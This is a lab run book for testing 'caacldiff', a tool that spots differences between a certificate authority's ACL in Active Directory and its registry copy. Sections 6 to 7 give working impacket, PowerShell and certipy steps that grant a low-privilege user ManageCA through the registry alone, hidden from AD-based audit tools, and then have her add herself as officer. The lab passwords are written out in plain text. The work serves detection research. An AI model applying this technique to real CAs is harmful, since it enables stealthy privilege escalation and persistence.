# caacldiff live checklist, lab.local

Run book for T7 and H11. Everything here is inside chengo's own lab. No
confirmations needed; take a VirtualBox snapshot of CA01 and DC01 first.

| Item | Value |
|---|---|
| Domain | `lab.local` |
| DC | `10.0.0.10` (DC01) |
| CA host | `10.0.0.11` (CA01) |
| CA name | `LAB-CA01-CA` |
| Admin | `Administrator` / `P@ssw0rd` |
| Low-priv user | `alice` / `P@ssw0rd` |

The acceptance test has three observations: zero diff on a clean CA, both
copies show alice after `certsrv.msc`, and exactly one registry-only ACE after
a registry-only edit with `--fail-on-diff` returning 2.

## 0. Preconditions

- The CA is installed on CA01 and the AD object exists under
  `CN=Certification Authorities`.
- `alice` can authenticate. She does not need any CA right for the baseline.
- The shell commands below run in WSL from
  `caacldiff/` unless marked `cmd` or `powershell`.

```sh
python3 -m venv --system-site-packages .venv
.venv/bin/python -m pytest -q            # expect 41 passed
```

If pytest fails here, stop; the live run is not the problem.

## 1. Baseline, live, as Administrator

```sh
./bin/caacldiff --ca-host 10.0.0.11 --ca-name LAB-CA01-CA \
    --dc-ip 10.0.0.10 -u Administrator@lab.local -p 'P@ssw0rd' \
    --json-out /tmp/caacldiff-baseline.json
```

Record from the output:

- the registry `offset` line and any `prefix ... byte(s)` value (this is the
  offset the T7 spec asks the lab to confirm);
- `AD ... ACE(s), registry ... ACE(s)`;
- `state: identical` and all three sections.

A clean CA should be `state: identical` with `AD-only 0` and
`registry-only 0`. If the AD side shows extra inherited ACEs, re-run with
`--exclude-inherited` and note it: inherited container noise is not an H11
divergence.

## 2. Baseline, as alice

The registry key normally denies a plain user. This is the shape an auditor
gets when the CA-side read is not available.

```sh
./bin/caacldiff --ca-host 10.0.0.11 --ca-name LAB-CA01-CA \
    --dc-ip 10.0.0.10 -u alice@lab.local -p 'P@ssw0rd'
```

Expected: the AD side parses, the registry side reports a read error and the
exit is 2. Record the exact impacket error text; it is publishable evidence
that the registry copy needs CA-side read access.

## 3. Offline export and the header offset

On CA01:

```cmd
certutil -getreg CA\Security > C:\lab\ca-security.txt
reg export "HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\LAB-CA01-CA" C:\lab\ca-before.reg /y
```

The AD side as raw bytes (PowerShell, on DC01 or any host with RSAT):

```powershell
$config = (Get-ADRootDSE).ConfigurationNamingContext
$ca = Get-ADObject "CN=LAB-CA01-CA,CN=Certification Authorities,CN=Public Key Services,CN=Services,$config" -Properties nTSecurityDescriptor
[IO.File]::WriteAllBytes("C:\lab\ad_sd.bin", $ca.nTSecurityDescriptor.GetSecurityDescriptorBinaryForm())
```

Copy both files into WSL (`./artifacts/...` works) and run offline:

```sh
./bin/caacldiff --registry-blob ./artifacts/ca-security.txt \
    --ad-sd ./artifacts/ad_sd.bin \
    --sid-map /tmp/sids.json --json-out /tmp/caacldiff-offline.json
```

Record the printed `offset`. The value is the lab answer to "the CA stores a
serialised SD, not a plain SECURITY_DESCRIPTOR; document the offset". If it
is 0, say so; if it is not 0, say how many prefix bytes and whether they look
like a certutil artefact or a real header.

`--sid-map` is only for readable names offline. Without it, SIDs still diff
correctly.

## 4. Acceptance 1: clean baseline is zero diff

From section 1 or 3, assert:

- `state: identical`;
- `AD-only 0`, `registry-only 0`;
- `./bin/caacldiff ... --fail-on-diff` exits 0.

Save the JSON as `evidence/t7-baseline.json`.

## 5. Acceptance 2: alice ManageCA through certsrv.msc updates both sides

On CA01, `certsrv.msc`, right-click `LAB-CA01-CA`, Properties, Security, Add
`LAB\alice`, tick `Manage CA`, Apply. Restart the service so the in-memory
ACL is reloaded:

```cmd
net stop certsvc && net start certsvc
```

Then run section 1 again. Assert:

- alice's SID appears in `BOTH`, mask `0x00000001`, rights
  `ManageCA, Read`;
- `AD-only 0`, `registry-only 0`;
- exit 0 with `--fail-on-diff`.

If the AD copy does not show alice, wait for replication and repeat the AD
read. Record the delta and the timing: that is already an H11 observation,
but not the acceptance case.

## 6. Acceptance 3: registry-only edit gives exactly one registry-only ACE

Do this on CA01, as Administrator, after exporting the current value in
section 3. The goal is to add one allow ACE for alice with mask `0x1`
(ManageCA) to the registry `Security` value and to leave AD untouched.

### 6.1 Craft the blob in WSL

First extract the raw registry value on CA01:

```powershell
$key = [Microsoft.Win32.Registry]::LocalMachine.OpenSubKey("SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\LAB-CA01-CA", $false)
[IO.File]::WriteAllBytes("C:\lab\security_value.bin", $key.GetValue("Security"))
$key.Close()
```

Then, in WSL, use impacket to read the exported blob, append the ACE, and
write a new raw file. The wrapper (if any) must be removed first;
`certutil -getreg` output starts at the descriptor, a `.bin` export is
already the value.

```sh
.venv/bin/python - <<'PY'
from impacket.ldap import ldaptypes

raw = open("./artifacts/security_value.bin", "rb").read()
sd = ldaptypes.SR_SECURITY_DESCRIPTOR(data=raw)

ace = ldaptypes.ACE()
ace["AceType"] = ldaptypes.ACCESS_ALLOWED_ACE.ACE_TYPE
ace["AceFlags"] = 0
body = ldaptypes.ACCESS_ALLOWED_ACE()
body["Mask"] = ldaptypes.ACCESS_MASK()
body["Mask"]["Mask"] = 0x1
sid = ldaptypes.LDAP_SID()
sid.fromCanonical("S-1-5-21-<domain>-1105")   # alice's SID from `whoami /user`
body["Sid"] = sid
ace["Ace"] = body
sd["Dacl"].aces.append(ace)
open("./artifacts/security_new.bin", "wb").write(sd.getData())
print("aces:", len(sd["Dacl"].aces))
PY
```

Copy `security_new.bin` back to `C:\lab\` before section 6.2.

### 6.2 Write only the registry copy

```powershell
$key = [Microsoft.Win32.Registry]::LocalMachine.OpenSubKey("SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\LAB-CA01-CA", $true)
$bytes = [IO.File]::ReadAllBytes("C:\lab\security_new.bin")
$key.SetValue("Security", $bytes, [Microsoft.Win32.RegistryValueKind]::Binary)
$key.Close()
```

Do not use `certsrv.msc`, `certutil -setreg` or the CA API here. Those paths
write both copies, which defeats the test. Direct `SetValue` on the registry
key is the registry-only edit.

### 6.3 Observe before and after restart

Run the diff immediately, then restart and run again:

```sh
./bin/caacldiff --ca-host 10.0.0.11 --ca-name LAB-CA01-CA \
    --dc-ip 10.0.0.10 -u Administrator@lab.local -p 'P@ssw0rd' \
    --json-out /tmp/caacldiff-registry-only-before-restart.json
```

```cmd
net stop certsvc && net start certsvc
```

```sh
./bin/caacldiff --ca-host 10.0.0.11 --ca-name LAB-CA01-CA \
    --dc-ip 10.0.0.10 -u Administrator@lab.local -p 'P@ssw0rd' \
    --fail-on-diff --json-out /tmp/caacldiff-registry-only-after-restart.json
```

Acceptance: in at least one of the two snapshots, `REGISTRY ONLY` contains
exactly one ACE for alice, mask `0x00000001`, rights `ManageCA, Read`, and
`--fail-on-diff` exits 2. The AD side must not contain that ACE.

If the restart re-publishes the registry value to AD and the diff disappears,
record it: H11 then means "divergence is observable only between the edit and
the service restart", which is still a persistence window and a false-negative
window for tools that read AD before the restart. Do not call it a failure;
call it the observed replication direction.

## 7. H11 decisive test: does the CA enforce the registry copy?

With the registry-only ACE in place and the service restarted (or not, record
which), run as Administrator:

```sh
certipy find -u Administrator@lab.local -p 'P@ssw0rd' \
    -dc-ip 10.0.0.10 -vulnerable -stdout
```

Expected if AD is stale: Certipy does not list alice as a CA administrator.
Then:

```sh
certipy ca -u alice@lab.local -p 'P@ssw0rd' -dc-ip 10.0.0.10 \
    -ca LAB-CA01-CA -add-officer alice
```

Record success or failure and the exact error. Success is the H11 primitive:
alice becomes an officer from a grant that AD does not show. Failure means
the CA reads AD (or reloads it), and H11 is falsified on this build; record
the build number and the restart state.

Cross-checks:

```sh
certipy ca -u alice@lab.local -p 'P@ssw0rd' -dc-ip 10.0.0.10 \
    -ca LAB-CA01-CA -list-templates
```

and, on CA01:

```cmd
certutil -getreg CA\Security
```

The registry value must still contain alice's ACE; the AD object must still
not.

## 8. Remove the ACE through AD and confirm the divergence

As Administrator, remove alice's ManageCA through `certsrv.msc` (or `dsacls`
on the CA object) and restart. Then run the diff again. Record whether the
registry ACE disappears (AD write propagates) or remains (registry is
authoritative and AD cleanup is incomplete). This is the persistence angle:
a surviving registry ACE after AD cleanup is the finding.

## 9. Restore

Preferred: revert the CA01 and DC01 snapshots. Otherwise:

```cmd
reg import C:\lab\ca-before.reg
net stop certsvc && net start certsvc
```

Confirm with a final `caacldiff` run that both sides are back to
`state: identical`, and that alice has no CA rights in either copy.

## 10. Evidence to keep

- `/tmp/caacldiff-baseline.json` (clean, zero diff, offset line);
- `/tmp/caacldiff-offline.json` (the printed offset and both source kinds);
- the `certsrv.msc` "both sides show alice" run;
- the registry-only run with exactly one `REGISTRY ONLY` ACE and exit 2;
- the pre-restart and post-restart snapshots, with timestamps;
- `certipy find` output and the `-add-officer` result for H11 step 5;
- `reg export` of the before state and the hash of the modified blob.

Do not put real lab secrets in the JSON; the tool stores SIDs, masks and
paths only, not passwords.
